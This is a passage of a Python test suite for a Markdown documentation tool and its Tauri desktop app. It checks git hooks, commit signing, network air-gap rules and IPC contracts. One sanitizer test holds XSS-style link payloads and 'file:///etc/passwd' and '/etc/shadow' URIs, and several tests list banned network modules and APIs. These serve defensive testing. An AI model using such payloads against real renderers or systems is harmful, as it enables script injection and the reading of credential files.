            self.assertEqual(self._sh(repo, 'touch "$(git rev-parse --git-path tdd-refactor)"').returncode, 0)
            mark = repo / ".git" / "tdd-refactor"
            self.assertTrue(mark.exists(), "the mark lives in .git/, never in the work tree or a commit")
            self.assertEqual(self._sh(repo, "git status --porcelain").stdout, "")
            self._touch(repo, "doc_kit/studio/js/app.js", "tests/test.py")
            r = self._sh(repo, "git commit -q -m x -- doc_kit/studio/js/app.js tests/test.py")
            self.assertEqual(r.returncode, 1)
            self.assertIn("refactoring", r.stderr)
            self.assertIn("tests/test.py", r.stderr)
            r = self._sh(repo, "git commit -q -m refactor -- doc_kit/studio/js/app.js")
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertFalse(mark.exists(), "post-commit must clear the mark so the next change starts with a test")
            self._touch(repo, "doc_kit/studio/js/app.js")
            self.assertEqual(self._sh(repo, "git commit -q -m x -- doc_kit/studio/js/app.js").returncode, 1)

    def test_concluding_a_merge_is_not_judged(self):
        with tempfile.TemporaryDirectory() as td:
            repo = self._repo(td)
            steps = [
                "git checkout -q -b side",
                "printf 'side\\n' > doc_kit/studio/js/app.js && git commit -q --no-verify -am side",
                "git checkout -q main",
                "printf 'main\\n' > doc_kit/studio/js/app.js && git commit -q --no-verify -am main",
            ]
            for step in steps:
                self.assertEqual(self._sh(repo, step).returncode, 0, step)
            self.assertNotEqual(self._sh(repo, "git merge -q side").returncode, 0, "expected a conflict")
            r = self._sh(repo, "printf 'both\\n' > doc_kit/studio/js/app.js && git add doc_kit/studio/js/app.js && git commit -q --no-edit")
            self.assertEqual(r.returncode, 0, r.stderr)

    def test_repository_hooks_run_the_gate(self):
        self.assertTrue(os.access(self.GATE, os.X_OK), ".githooks/tdd-gate must be executable")
        pre = (REPO / ".githooks" / "pre-commit").read_text(encoding="utf-8")
        post = (REPO / ".githooks" / "post-commit").read_text(encoding="utf-8")
        self.assertRegex(pre, r"tdd-gate\"? pre\b")
        self.assertRegex(post, r"tdd-gate\"? post\b")
        self.assertTrue(os.access(REPO / ".githooks" / "post-commit", os.X_OK))


class TestLocalGates(unittest.TestCase):
    HOOKS = REPO / ".githooks"

    def _env(self, **extra: str) -> dict:
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_") and k != "CI"}
        env.update(
            GIT_AUTHOR_NAME="t",
            GIT_AUTHOR_EMAIL="t@t",
            GIT_COMMITTER_NAME="t",
            GIT_COMMITTER_EMAIL="t@t",
            GIT_CONFIG_GLOBAL=os.devnull,
            GIT_CONFIG_SYSTEM=os.devnull,
        )
        env.update(extra)
        return env

    def _sh(self, cwd: pathlib.Path, line: str, **extra: str) -> subprocess.CompletedProcess:
        return subprocess.run(["sh", "-c", line], cwd=cwd, env=self._env(**extra), capture_output=True, text=True, timeout=120)

    def _pushing_repo(self, td: str, ci_exit: int = 0) -> pathlib.Path:
        root = pathlib.Path(td).resolve()
        self.assertEqual(self._sh(root, "git init -q --bare -b main remote.git").returncode, 0)
        repo = root / "work"
        repo.mkdir()
        (repo / "Makefile").write_text(f"ci:\n\t@echo ran >> ci.log\n\t@exit {ci_exit}\n", encoding="utf-8")
        self.assertEqual(self._sh(root, "ssh-keygen -q -t ed25519 -N '' -C t -f signing").returncode, 0)
        steps = (
            "git init -q -b main && git config gpg.format ssh && git config user.signingkey ../signing.pub"
            " && git config commit.gpgsign true && git add -A && git commit -q -m 'chore: start' && git remote add origin ../remote.git"
        )
        self.assertEqual(self._sh(repo, steps).returncode, 0)
        hook = repo / ".git" / "hooks" / "pre-push"
        hook.write_text(f'#!/bin/sh\nexec "{sys.executable}" "{self.HOOKS / "pre-push"}" "$@"\n', encoding="utf-8")
        hook.chmod(0o755)
        return repo

    def _commit(self, repo: pathlib.Path, subject: str) -> None:
        r = self._sh(repo, f"echo x >> f.txt && git add f.txt && git commit -q --no-verify -m '{subject}'")
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_commit_msg_checks_every_commit_in_a_range_and_exempts_merges(self):
        with tempfile.TemporaryDirectory() as td:
            repo = self._pushing_repo(td)
            self._commit(repo, "feat: one")
            self._commit(repo, "Bad message")
            self._commit(repo, "fix: three")
            lint = f'"{sys.executable}" "{self.HOOKS / "commit-msg"}" --range'
            r = self._sh(repo, f"{lint} HEAD~3..HEAD")
            self.assertEqual(r.returncode, 1, r.stderr)
            self.assertIn("Bad message", r.stderr)
            self.assertEqual(self._sh(repo, f"{lint} HEAD~1..HEAD").returncode, 0)
            self.assertEqual(self._sh(repo, f"{lint} HEAD").returncode, 0, "a single revision checks that commit only")
            self.assertEqual(self._sh(repo, f"{lint} HEAD~1").returncode, 1)
            steps = "git checkout -q -b side HEAD~1 && echo y > g.txt && git add g.txt && git commit -q -m 'docs: side' && git checkout -q main && git merge -q --no-ff --no-edit side"
            self.assertEqual(self._sh(repo, steps).returncode, 0)
            self.assertEqual(self._sh(repo, f"{lint} HEAD~1..HEAD").returncode, 0, "the merge commit itself is exempt")

    def test_pre_push_checks_every_pushed_message_then_runs_make_ci(self):
        with tempfile.TemporaryDirectory() as td:
            repo = self._pushing_repo(td)
            self._commit(repo, "Bad message")
            self._commit(repo, "fix: fine")
            r = self._sh(repo, "git push -q origin main")
            self.assertNotEqual(r.returncode, 0, "a bad message below the tip still stops the push")
            self.assertIn("Bad message", r.stderr)
            self.assertFalse((repo / "ci.log").exists(), "make ci is not run for a push that is refused anyway")
            self.assertEqual(self._sh(repo, "git reset -q --soft HEAD~2 && git commit -q --no-verify -m 'feat: squashed'").returncode, 0)
            r = self._sh(repo, "git push -q origin main")
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertEqual((repo / "ci.log").read_text(encoding="utf-8"), "ran\n")
            self._commit(repo, "feat: second")
            self.assertEqual(self._sh(repo, "git push -q origin main").returncode, 0)
            self.assertEqual((repo / "ci.log").read_text(encoding="utf-8"), "ran\nran\n", "only commits the remote lacks are judged")

    def test_pre_push_refuses_unsigned_commits(self):
        with tempfile.TemporaryDirectory() as td:
            repo = self._pushing_repo(td)
            r = self._sh(repo, "echo x >> f.txt && git add f.txt && git commit -q --no-verify --no-gpg-sign -m 'feat: unsigned'")
            self.assertEqual(r.returncode, 0, r.stderr)
            self._commit(repo, "fix: signed on top")
            r = self._sh(repo, "git push -q origin main")
            self.assertNotEqual(r.returncode, 0, "an unsigned commit below a signed tip still stops the push")
            self.assertIn("not signed", r.stderr)
            self.assertIn("feat: unsigned", r.stderr)
            self.assertFalse((repo / "ci.log").exists())
            self.assertEqual(self._sh(repo, "git rebase -q --exec 'git commit -q --amend --no-edit --no-verify' HEAD~2").returncode, 0)
            r = self._sh(repo, "git push -q origin main")
            self.assertEqual(r.returncode, 0, r.stderr)

    def test_pre_push_refuses_when_make_ci_fails_and_deleting_a_ref_runs_nothing(self):
        with tempfile.TemporaryDirectory() as td:
            repo = self._pushing_repo(td, ci_exit=1)
            r = self._sh(repo, "git push -q origin main")
            self.assertNotEqual(r.returncode, 0)
            self.assertIn("make ci", r.stderr)
            self.assertEqual(self._sh(repo, "git push -q --no-verify origin main HEAD:refs/heads/gone").returncode, 0)
            (repo / "ci.log").unlink()
            self.assertEqual(self._sh(repo, "git push -q origin :gone").returncode, 0, "a deletion carries no code")
            self.assertFalse((repo / "ci.log").exists())

    def test_setup_enables_every_hook_and_make_ci_refuses_without_them(self):
        make = (REPO / "Makefile").read_text(encoding="utf-8")
        self.assertTrue("chmod +x .githooks/*" in make, "make setup must enable every hook")
        self.assertTrue(re.search(r"(?m)^ci: check-hooks ", make), "make ci must start by checking the hooks")
        for hook in ("pre-commit", "commit-msg", "post-commit", "pre-push", "tdd-gate"):
            self.assertTrue(os.access(self.HOOKS / hook, os.X_OK), f".githooks/{hook} must be executable in git")
        off = {"GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": "core.hooksPath", "GIT_CONFIG_VALUE_0": "elsewhere"}
        r = self._sh(REPO, "make -s check-hooks", **off)
        self.assertNotEqual(r.returncode, 0, r.stdout)
        self.assertIn("make setup", r.stderr)
        on = {"GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": "core.hooksPath", "GIT_CONFIG_VALUE_0": ".githooks"}
        self.assertEqual(self._sh(REPO, "make -s check-hooks", **on).returncode, 0)
        self.assertEqual(self._sh(REPO, "make -s check-hooks", CI="true", **off).returncode, 0, "CI clones run no hooks")

    def test_lint_commit_checks_the_range_ci_was_given(self):
        make = (REPO / "Makefile").read_text(encoding="utf-8")
        self.assertTrue('.githooks/commit-msg --range "$(COMMIT_RANGE)"' in make, "lint-commit checks a range, not only the tip")
        wf = (REPO / ".github" / "workflows" / "test.yml").read_text(encoding="utf-8")
        step = wf[wf.index("- name: make lint-commit") :][:900]
        self.assertIn("github.event.pull_request.base.sha", step)
        self.assertIn("github.event.pull_request.head.sha", step, "a PR checks its own commits, not GitHub's merge commit")
        self.assertIn("github.event.before", step)
        self.assertIn("make lint-commit", step)


BROWSER_LAUNCH_MARKERS = tuple("-" + "-" + flag for flag in ("headless", "remote-debugging")) + ("_find_browser" + "()",)


class TestArchitectureInvariants(unittest.TestCase):
    def test_no_test_starts_a_real_browser(self):
        self.assertEqual(os.environ["DOCKIT_BROWSER"], str(REPO / "tests" / "no-browser-in-tests"))
        self.assertFalse((REPO / "tests" / "no-browser-in-tests").exists())
        launching = [
            f"{path.relative_to(REPO)}:{number}"
            for path in sorted((REPO / "tests").glob("*.py"))
            for number, line in enumerate(path.read_text(encoding="utf-8").splitlines(), 1)
            if any(flag in line for flag in BROWSER_LAUNCH_MARKERS)
        ]
        self.assertEqual(launching, [], "a test would start a real browser, which reaches the macOS keychain")

    def test_cli_imports_nothing_that_reaches_the_network(self):
        pyproject = (REPO / "pyproject.toml").read_text(encoding="utf-8")
        m = re.search(r"(?ms)^\[tool\.ruff\].*?^include\s*=\s*\[(.*?)\]", pyproject)
        self.assertIsNotNone(m, "missing [tool.ruff].include in pyproject.toml")
        patterns = re.findall(r'"([^"]+)"', m.group(1))
        py_files = sorted({p for pat in patterns for p in REPO.glob(pat) if p.is_file()})
        self.assertGreaterEqual(len(py_files), 9)
        package_modules = set((REPO / "doc_kit").rglob("*.py"))
        self.assertGreaterEqual(len(package_modules), 14)
        self.assertEqual(package_modules - set(py_files), set(), "every doc_kit module must be linted and import-checked")
        for py_file in py_files:
            tree = ast.parse(py_file.read_text(encoding="utf-8"), filename=str(py_file))
            rel = py_file.relative_to(REPO).as_posix()
            if rel.startswith(("doc_kit/", "skills/doc-kit/")):
                self._assert_the_shipped_cli_module_reaches_no_network(tree, rel)

    NETWORK_IMPORTS = {
        "urllib.request",
        "http.client",
        "socket",
        "ssl",
        "ftplib",
        "smtplib",
        "poplib",
        "imaplib",
        "telnetlib",
        "xmlrpc",
        "importlib.import_module",
    }
    SCRIPT_LOADER_IMPORTS = {"importlib.util", "importlib.machinery"}
    FORBIDDEN_IN_THE_SHIPPED_CLI = NETWORK_IMPORTS | SCRIPT_LOADER_IMPORTS
    WILDCARD_BANNED_PARENTS = {"urllib", "http", "xmlrpc", "importlib"}
    DYNAMIC_IMPORT_NAMES = {"__import__", "import_module"}

    def _assert_the_shipped_cli_module_reaches_no_network(self, tree, rel: str):
        checks = {
            ast.Import: self._assert_import_reaches_no_network,
            ast.ImportFrom: self._assert_from_import_reaches_no_network,
            ast.Name: lambda node, rel: self._assert_no_dynamic_import(node.id, "reference", rel),
            ast.Attribute: lambda node, rel: self._assert_no_dynamic_import(node.attr, "attribute", rel),
        }
        for node in ast.walk(tree):
            check = checks.get(type(node))
            if check:
                check(node, rel)

    def _assert_import_reaches_no_network(self, node, rel: str):
        for alias in node.names:
            top = alias.name.split(".")[0]
            self.assertNotEqual(alias.name, "importlib", f"bare importlib import in {rel}")
            self.assertNotIn(alias.name, self.FORBIDDEN_IN_THE_SHIPPED_CLI, f"outbound net import {alias.name!r} in {rel}")
            self.assertNotIn(top, self.FORBIDDEN_IN_THE_SHIPPED_CLI, f"outbound net import {alias.name!r} in {rel}")

    def _assert_from_import_reaches_no_network(self, node, rel: str):
        if node.level != 0 or not node.module:
            return
        top = node.module.split(".")[0]
        self.assertNotIn(node.module, self.FORBIDDEN_IN_THE_SHIPPED_CLI, f"outbound net import {node.module!r} in {rel}")
        self.assertNotIn(top, self.FORBIDDEN_IN_THE_SHIPPED_CLI, f"outbound net import {node.module!r} in {rel}")
        for alias in node.names:
            if alias.name == "*":
                self.assertNotIn(top, self.WILDCARD_BANNED_PARENTS, f"wildcard import from {node.module!r} in {rel}")
            full = f"{node.module}.{alias.name}"
            self.assertNotIn(full, self.FORBIDDEN_IN_THE_SHIPPED_CLI, f"outbound net import {full!r} in {rel}")

    def _assert_no_dynamic_import(self, name: str, kind: str, rel: str):
        self.assertNotIn(name, self.DYNAMIC_IMPORT_NAMES, f"dynamic import {kind} {name!r} in {rel}")

    @staticmethod
    def _parse_cargo_tables(cargo_toml: pathlib.Path) -> dict:
        tables = {}
        current = None
        for line in cargo_toml.read_text(encoding="utf-8").splitlines():
            st = line.strip()
            if not st or st.startswith("#"):
                continue
            if st.startswith("["):
                current = st
                tables.setdefault(current, set())
                continue
            if current is not None and "=" in st:
                tables[current].add(st.split("=", 1)[0].strip())
        return tables

    @classmethod
    def _dep_tables(cls, cargo_toml: pathlib.Path) -> dict:
        tables = cls._parse_cargo_tables(cargo_toml)
        return {hdr: keys for hdr, keys in tables.items() if "dependencies" in hdr.lower() or hdr.lower().startswith("[target.")}

    def test_rust_direct_dependencies_capabilities_and_forbid_unsafe(self):
        root_toml_path = REPO / "Cargo.toml"
        root_toml = root_toml_path.read_text(encoding="utf-8")
        self.assertRegex(root_toml, r'(?ms)^\[workspace\.lints\.rust\].*?^unsafe_code\s*=\s*"forbid"')
        self.assertEqual(self._dep_tables(root_toml_path), {})

        core_toml = REPO / "crates" / "dockit-core" / "Cargo.toml"
        self.assertRegex(core_toml.read_text(encoding="utf-8"), r"(?ms)^\[lints\]\s*\nworkspace\s*=\s*true\b")
        self.assertEqual(
            self._dep_tables(core_toml),
            {"[dependencies]": {"serde", "serde_json", "url"}},
            "url is already in the desktop tree through tauri and parses external links strictly (#109)",
        )

        studio_toml = REPO / "desktop" / "src-tauri" / "Cargo.toml"
        studio_text = studio_toml.read_text(encoding="utf-8")
        self.assertRegex(studio_text, r"(?ms)^\[lints\]\s*\nworkspace\s*=\s*true\b")
        self.assertEqual(
            self._dep_tables(studio_toml),
            {
                "[build-dependencies]": {"tauri-build"},
                "[dependencies]": {"dockit-core", "tauri", "tauri-plugin-dialog", "tauri-plugin-opener"},
            },
            "tauri-plugin-opener hands a checked http(s) URL to the OS browser after a native confirm (#109)",
        )
        self.assertRegex(studio_text, r'(?m)^tauri\s*=\s*\{\s*version\s*=\s*"2",\s*features\s*=\s*\[\]\s*\}')
        self.assertRegex(
            studio_text,
            r'(?m)^tauri-plugin-dialog = "2"$',
            "default features keep the GTK backend on Linux: rfd's zenity backend (`xdg-portal`) reports a dialog "
            "closed with Escape as the second custom button, which in the external-link confirm is 「開く」",
        )
        self.assertRegex(studio_text, r'(?m)^tauri-plugin-opener = "2"$')
        self.assertRegex(studio_text, r'(?m)^tauri-build\s*=\s*\{\s*version\s*=\s*"2",\s*features\s*=\s*\[\]\s*\}')

        cap = json.loads((REPO / "desktop" / "src-tauri" / "capabilities" / "default.json").read_text(encoding="utf-8"))
        self.assertEqual(
            cap.get("permissions"),
            [],
            "Studio invokes only the app's own commands and Rust drives the dialog and opener plugins: the WebView gets no permission",
        )
        lib_rs = (REPO / "desktop" / "src-tauri" / "src" / "lib.rs").read_text(encoding="utf-8")
        self.assertNotIn("tauri_plugin_opener", lib_rs, "the opener is not registered as a plugin: Rust calls its free function")
        rust_src = "\n".join(p.read_text(encoding="utf-8") for p in sorted((REPO / "desktop" / "src-tauri" / "src").glob("*.rs")))
        self.assertEqual(re.findall(r"tauri_plugin_opener::\w+", rust_src), ["tauri_plugin_opener::open_url"])

        tauri_conf = json.loads((REPO / "desktop" / "src-tauri" / "tauri.conf.json").read_text(encoding="utf-8"))
        self.assertFalse(tauri_conf.get("app", {}).get("withGlobalTauri", False))

    def test_external_links_open_only_after_the_rust_check_and_a_native_confirm(self):
        cmd_src = (REPO / "desktop" / "src-tauri" / "src" / "commands.rs").read_text(encoding="utf-8")
        lib_src = (REPO / "desktop" / "src-tauri" / "src" / "lib.rs").read_text(encoding="utf-8")
        start = cmd_src.index("pub async fn open_external_url(")
        body = cmd_src[start : cmd_src.index("\n}\n", start)]
        steps = [
            "check_external_url(&url)",
            ".try_begin()",
            "spawn_blocking(",
            ".message(url.prompt_message())",
            ".title(EXTERNAL_LINK_TITLE)",
            "OkCancelCustom(\n                EXTERNAL_LINK_CANCEL.to_string(),\n                EXTERNAL_LINK_OPEN.to_string(),",
            ".blocking_show_with_result()",
            "if label == EXTERNAL_LINK_OPEN",
            "tauri_plugin_opener::open_url(url.as_str(), None::<&str>)",
        ]
        at = [body.find(step) for step in steps]
        self.assertNotIn(-1, at, dict(zip(steps, at)))
        self.assertEqual(at, sorted(at), "check, then one dialog at a time, then ask, then open only on 「開く」")
        self.assertEqual(body.count("open_url("), 1)
        self.assertRegex(lib_src, r"\.manage\(ExternalLinkState::default\(\)\)")
        cap = json.loads((REPO / "desktop" / "src-tauri" / "capabilities" / "default.json").read_text(encoding="utf-8"))
        self.assertEqual(
            cap.get("permissions"), [], "the untrusted WebView gets no permission, so it cannot reach the opener plugin itself"
        )

    def test_studio_js_airgap_network_and_storage_static_contract(self):
        allowed_storage_keys = {"dk-ed-size", "dk-side-w", "dk-split-ratio", "dk-studio-draft"}
        studio_sources = [REPO / "doc_kit" / "studio" / "index.html", *sorted((REPO / "doc_kit" / "studio" / "js").glob("*.js"))]
        for src_file in studio_sources:
            text = src_file.read_text(encoding="utf-8")
            rel = src_file.relative_to(REPO).as_posix()
            for forbidden in ("XMLHttpRequest", "WebSocket", "EventSource", "sendBeacon"):
                self.assertNotIn(forbidden, text, f"forbidden network API {forbidden} in {rel}")
            for m in re.finditer(r"\bfetch\s*\(\s*([^,\n)]+)", text):
                arg = m.group(1).strip()
                self.assertTrue(
                    arg.startswith("'/__api/") or arg.startswith('"/__api/'),
                    f"non-loopback fetch() in {rel}: {arg}",
                )
            self.assertIsNone(
                re.search(r"\.src\s*=\s*[^;\n]*(?:https?:|//)", text, flags=re.I),
                f"external .src assignment in {rel}",
            )
            for m in re.finditer(r"localStorage\.setItem\s*\(\s*([^,\n)]+)", text):
                raw_key = m.group(1).strip()
                km = re.fullmatch(r"['\"]([^'\"]+)['\"]", raw_key)
                self.assertIsNotNone(km, f"non-literal localStorage.setItem key {raw_key!r} in {rel}")
                key = km.group(1)
                self.assertIn(key, allowed_storage_keys, f"unexpected localStorage key {key!r} in {rel}")

    def test_python_links_and_images_neutralize_all_dangerous_uri_schemes(self):
        md = (
            "# URI Check\n\n"
            "[js](javascript:alert(1))\n"
            "[JS](  JaVaScRiPt:alert(1))\n"
            "[vb](vbscript:msgbox(1))\n"
            "[dt](data:text/html,<script>alert(1)</script>)\n"
            "[fl](file:///etc/passwd)\n\n"
            "![ijs](javascript:alert`2`)\n\n"
            "Inline ![ivb](vbscript:msgbox) ![idt](data:text/html,<svg onload=alert`1`>) ![ifl](file:///etc/shadow)"
            " ![iJS]( JaVa\tScRiPt:x) and ![ok](data:image/png;base64,iVBORw0KGgo=)\n"
        )
        with tempfile.TemporaryDirectory() as td:
            src = pathlib.Path(td) / "uri.md"
            src.write_text(md, encoding="utf-8")
            out = doc_kit.page.build_markdown_file(src, kit_css=BUILT_CSS.read_text(encoding="utf-8").strip())
        hrefs = re.findall(r'href="([^"]*)"', out, flags=re.I)
        self.assertGreaterEqual(len(hrefs), 5)
        srcs = re.findall(r'<img[^>]*\bsrc="([^"]*)"', out, flags=re.I)
        self.assertEqual(len(srcs), 6, out)
        self.assertIn("data:image/png;base64,iVBORw0KGgo=", srcs, "a data: image must survive")
        for attr in hrefs + [s for s in srcs if not s.startswith("data:image/")]:
            low = re.sub(r"[\x00-\x20]+", "", attr).lower()
            for bad in ("javascript:", "vbscript:", "data:", "file:"):
                self.assertFalse(low.startswith(bad), f"dangerous URI scheme leaked: {attr!r}")

    def test_airgap_dep_checker_script_and_clippy_env_guard(self):
        script_path = REPO / "desktop" / "scripts" / "check-airgap-deps.py"
        loader = importlib.machinery.SourceFileLoader("check_airgap_deps", str(script_path))
        spec = importlib.util.spec_from_loader("check_airgap_deps", loader)
        mod = importlib.util.module_from_spec(spec)
        loader.exec_module(mod)

        clean_tree = "doc-kit-studio v0.9.0\ntokio v1.54.1 bytes,default,fs,io-util,rt,rt-multi-thread,sync\ntauri v2.13.0 default\n"
        self.assertEqual(mod.find_forbidden_deps(clean_tree, "aarch64-apple-darwin"), [])

        bad_tree = "doc-kit-studio v0.9.0\nsocket2 v0.5.7 all\ntokio v1.54.1 bytes,net,rt\nreqwest v0.12.0 default\n"
        self.assertEqual(
            mod.find_forbidden_deps(bad_tree, "x86_64-pc-windows-msvc"),
            [
                "x86_64-pc-windows-msvc:reqwest",
                "x86_64-pc-windows-msvc:socket2",
                "x86_64-pc-windows-msvc:tokio[net]",
            ],
        )

        makefile_text = (REPO / "Makefile").read_text(encoding="utf-8")
        self.assertRegex(
            makefile_text,
            r"(?m)^lint-rust:[^\n]*\n(?:\t[^\n]*\n)*?\t[^\n]*desktop/scripts/check-airgap-deps\.py",
            "Makefile lint-rust target must invoke desktop/scripts/check-airgap-deps.py",
        )

        clippy_toml = (REPO / "clippy.toml").read_text(encoding="utf-8")
        self.assertIn("std::env::set_var", clippy_toml)
        self.assertIn("std::env::remove_var", clippy_toml)


class TestDesktopIpcContracts(unittest.TestCase):
    @staticmethod
    def _extract_balanced(text: str, open_idx: int, open_ch: str, close_ch: str, quotes: str = "'\"`") -> str:
        assert text[open_idx] == open_ch
        depth = 0
        i = open_idx
        while i < len(text):
            ch = text[i]
            if ch in quotes:
                i = end_of_quoted_string(text, i)
                continue
            comment_end = end_of_js_comment(text, i)
            if comment_end is not None:
                i = comment_end
                continue
            if ch == open_ch:
                depth += 1
            if ch == close_ch:
                depth -= 1
            if ch == close_ch and depth == 0:
                return text[open_idx + 1 : i]
            i += 1
        raise AssertionError(f"unbalanced {open_ch}{close_ch} starting at {open_idx}")

    @staticmethod
    def _split_top_level(text: str, quotes: str = "'\"`") -> list:
        parts = []
        segment_start = 0
        depth = 0
        i = 0
        while i < len(text):
            ch = text[i]
            if ch in quotes:
                i = end_of_quoted_string(text, i)
                continue
            if ch in "({[<":
                depth += 1
            elif ch in ")}]>":
                depth = max(0, depth - 1)
            elif ch == "," and depth == 0:
                parts.append(text[segment_start:i].strip())
                segment_start = i + 1
            i += 1
        parts.append(text[segment_start:].strip())
        return [part for part in parts if part]

    @staticmethod
    def _snake_to_camel(name: str) -> str:
        parts = name.split("_")
        return parts[0] + "".join(p.capitalize() for p in parts[1:])

    def _parse_js_object_keys(self, obj_literal: str) -> set:
        s = obj_literal.strip()
        self.assertTrue(s.startswith("{") and s.endswith("}"), f"expected JS object literal, got {s!r}")
        inner = self._extract_balanced(s, 0, "{", "}")
        keys = set()
        for entry in self._split_top_level(inner):
            colon_idx = index_of_the_top_level_colon(entry)
            key_or_es6_shorthand_identifier = entry[:colon_idx].strip() if colon_idx != -1 else entry.strip()
            raw_key = key_or_es6_shorthand_identifier.strip("'\"")
            self.assertRegex(raw_key, r"^[A-Za-z_$][\w$]*$", f"unexpected JS object key {raw_key!r} in {entry!r}")
            keys.add(raw_key)
        return keys

    def _parse_js_object_top_level_members(self, obj_body: str) -> set:
        members = set()
        depth = 0
        i = 0
        while i < len(obj_body):
            ch = obj_body[i]
            if ch in ("'", '"', "`"):
                i = end_of_quoted_string(obj_body, i)
                continue
            comment_end = end_of_js_comment(obj_body, i)
            if comment_end is not None:
                i = comment_end
                continue
            member = re.match(r"(?:async\s+)?([A-Za-z_$][\w$]*)\s*(?:\(|:)", obj_body[i:]) if depth == 0 else None
            if member:
                members.add(member.group(1))
                i += member.end() - 1
                continue
            if ch in "({[":
                depth += 1
            elif ch in ")}]":
                depth = max(0, depth - 1)
            i += 1
        return members

    def _ipc_argument_keys(self, fn_name: str, param_text: str) -> set:
        keys = set()
        for param in self._split_top_level(param_text, quotes='"'):
            self.assertIn(":", param, f"unexpected Rust param syntax {param!r} in {fn_name}")
            pname, ptype = [s.strip() for s in param.split(":", 1)]
            if any(tok in ptype for tok in ("tauri::State", "tauri::AppHandle", "tauri::Window", "tauri::WebviewWindow")):
                continue
            keys.add(self._snake_to_camel(pname))
        return keys

    def _tauri_commands_with_webview_params_and_body(self, cmd_src: str) -> dict:
        commands = {}
        for m in re.finditer(r"#\[tauri::command\]\s*pub\s+(?:async\s+)?fn\s+([a-z_][a-z0-9_]*)\s*\(", cmd_src):
            param_text = self._extract_balanced(cmd_src, m.end() - 1, "(", ")", quotes='"')
            body_open = cmd_src.index("{", m.end() + len(param_text))
            body = self._extract_balanced(cmd_src, body_open, "{", "}", quotes='"')
            params = [p.split(":", 1)[0].strip() for p in self._split_top_level(param_text, quotes='"')]
            webview = [p for p in params if self._snake_to_camel(p) in self._ipc_argument_keys(m.group(1), param_text)]
            commands[m.group(1)] = (webview, body)
        return commands

    @staticmethod
    def _names_a_path(param: str, body: str) -> bool:
        if re.fullmatch(r"path|root|dir|folder|file|\w+_(?:path|root|dir|folder|file)", param):
            return True
        return re.search(rf"\b(?:PathBuf::from|Path::new)\(&?{re.escape(param)}\b", body) is not None

    def test_every_desktop_command_that_takes_a_webview_path_authorizes_it_through_authorized_scope(self):
        cmd_src = (REPO / "desktop" / "src-tauri" / "src" / "commands.rs").read_text(encoding="utf-8")
        commands = self._tauri_commands_with_webview_params_and_body(cmd_src)
        self.assertGreater(len(commands), 5)
        file_io = r"\b(?:read_verified|write_verified|write_explicit_atomic|list_markdown|search_files)\("
        with_a_path = {name: body for name, (webview, body) in commands.items() if any(self._names_a_path(p, body) for p in webview)}
        self.assertGreaterEqual(len(with_a_path), 3, sorted(commands))
        for name, (_webview, body) in commands.items():
            self.assertNotRegex(body, r"\b(?:std::)?fs::", f"{name}: file I/O goes through dockit_core, not std::fs")
        for name, body in with_a_path.items():
            grant = re.search(r"\.authorize_(?:read|write|dir)\(", body)
            self.assertIsNotNone(grant, f"{name} takes a path from the WebView: authorize it through AuthorizedScope")
            first_io = re.search(file_io, body)
            self.assertTrue(first_io is None or grant.start() < first_io.start(), f"{name}: authorize the path before any file I/O")
            self.assertNotIn("write_explicit_atomic(", body, f"{name}: a WebView path is never written without a grant")

    def _tauri_invoke_calls_with_a_literal_command_name(self, src: str) -> list:
        calls = []
        for m in re.finditer(r"\btauriInvoke\s*\(", src):
            args = self._split_top_level(self._extract_balanced(src, m.end() - 1, "(", ")"))
            literal_command_name = re.fullmatch(r"['\"]([a-z_][a-z0-9_]*)['\"]", args[0]) if args else None
            if not literal_command_name:
                continue
            arg_keys = self._parse_js_object_keys(args[1]) if len(args) >= 2 else set()
            calls.append((literal_command_name.group(1), arg_keys))
        return calls

    def test_tauri_commands_and_camelcase_arguments_match_studio_js(self):
        lib_src = (REPO / "desktop" / "src-tauri" / "src" / "lib.rs").read_text(encoding="utf-8")
        cmd_src = (REPO / "desktop" / "src-tauri" / "src" / "commands.rs").read_text(encoding="utf-8")

        hm = re.search(r"tauri::generate_handler!\s*\[", lib_src)
        self.assertIsNotNone(hm, "missing tauri::generate_handler![] in desktop/src-tauri/src/lib.rs")
        handler_body = self._extract_balanced(lib_src, hm.end() - 1, "[", "]", quotes='"')
        registered = set(re.findall(r"commands::([a-z_][a-z0-9_]*)", handler_body))
        self.assertTrue(registered, "expected at least one registered Tauri command")

        camel_case_ipc_keys_by_command: dict = {}
        for m in re.finditer(r"#\[tauri::command\]\s*pub\s+(?:async\s+)?fn\s+([a-z_][a-z0-9_]*)\s*\(", cmd_src):
            param_text = self._extract_balanced(cmd_src, m.end() - 1, "(", ")", quotes='"')
            camel_case_ipc_keys_by_command[m.group(1)] = self._ipc_argument_keys(m.group(1), param_text)
        rust_params = camel_case_ipc_keys_by_command

        self.assertEqual(
            set(rust_params.keys()),
            registered,
            "#[tauri::command] definitions in commands.rs must match generate_handler![] in lib.rs",
        )

        js_calls: dict = {}
        for js_file in sorted((REPO / "doc_kit" / "studio" / "js").glob("*.js")):
            for cmd_name, arg_keys in self._tauri_invoke_calls_with_a_literal_command_name(js_file.read_text(encoding="utf-8")):
                js_calls.setdefault(cmd_name, []).append((js_file.name, arg_keys))
        self.assertEqual(
            set(js_calls.keys()),
            registered,
            f"Studio JS tauriInvoke commands {sorted(js_calls)} != Rust handlers {sorted(registered)}",
        )
        for cmd_name, calls in sorted(js_calls.items()):
            expected = rust_params[cmd_name]
            for fname, actual in calls:
                self.assertEqual(
                    actual,
                    expected,
                    f"IPC arg mismatch for {cmd_name!r} in {fname}: JS passed {sorted(actual)}, Rust expects {sorted(expected)}",
                )

    def test_studio_speaks_one_language_in_its_page_and_native_menus_issue_90(self):
        page = (REPO / "doc_kit" / "studio" / "index.html").read_text(encoding="utf-8")
        menu_src = (REPO / "desktop" / "src-tauri" / "src" / "menu.rs").read_text(encoding="utf-8")
        commands_js = (REPO / "doc_kit" / "studio" / "js" / "commands.js").read_text(encoding="utf-8")
        self.assertRegex(page, r'<html lang="ja"', "the Studio page is Japanese, so the native menu is too")
        js_labels = dict(re.findall(r"^\s*\{\s*id:\s*'([^']+)',\s*label:\s*'([^']+)'", commands_js, flags=re.M))
        native = dict(re.findall(r'menu_item\(\s*app\s*,\s*"([^"]+)"\s*,\s*"([^"]*)"', menu_src))
        self.assertTrue(native)
        japanese = re.compile(r"[぀-ヿ一-鿿]")
        for cid, label in native.items():
            if cid == "app-quit":
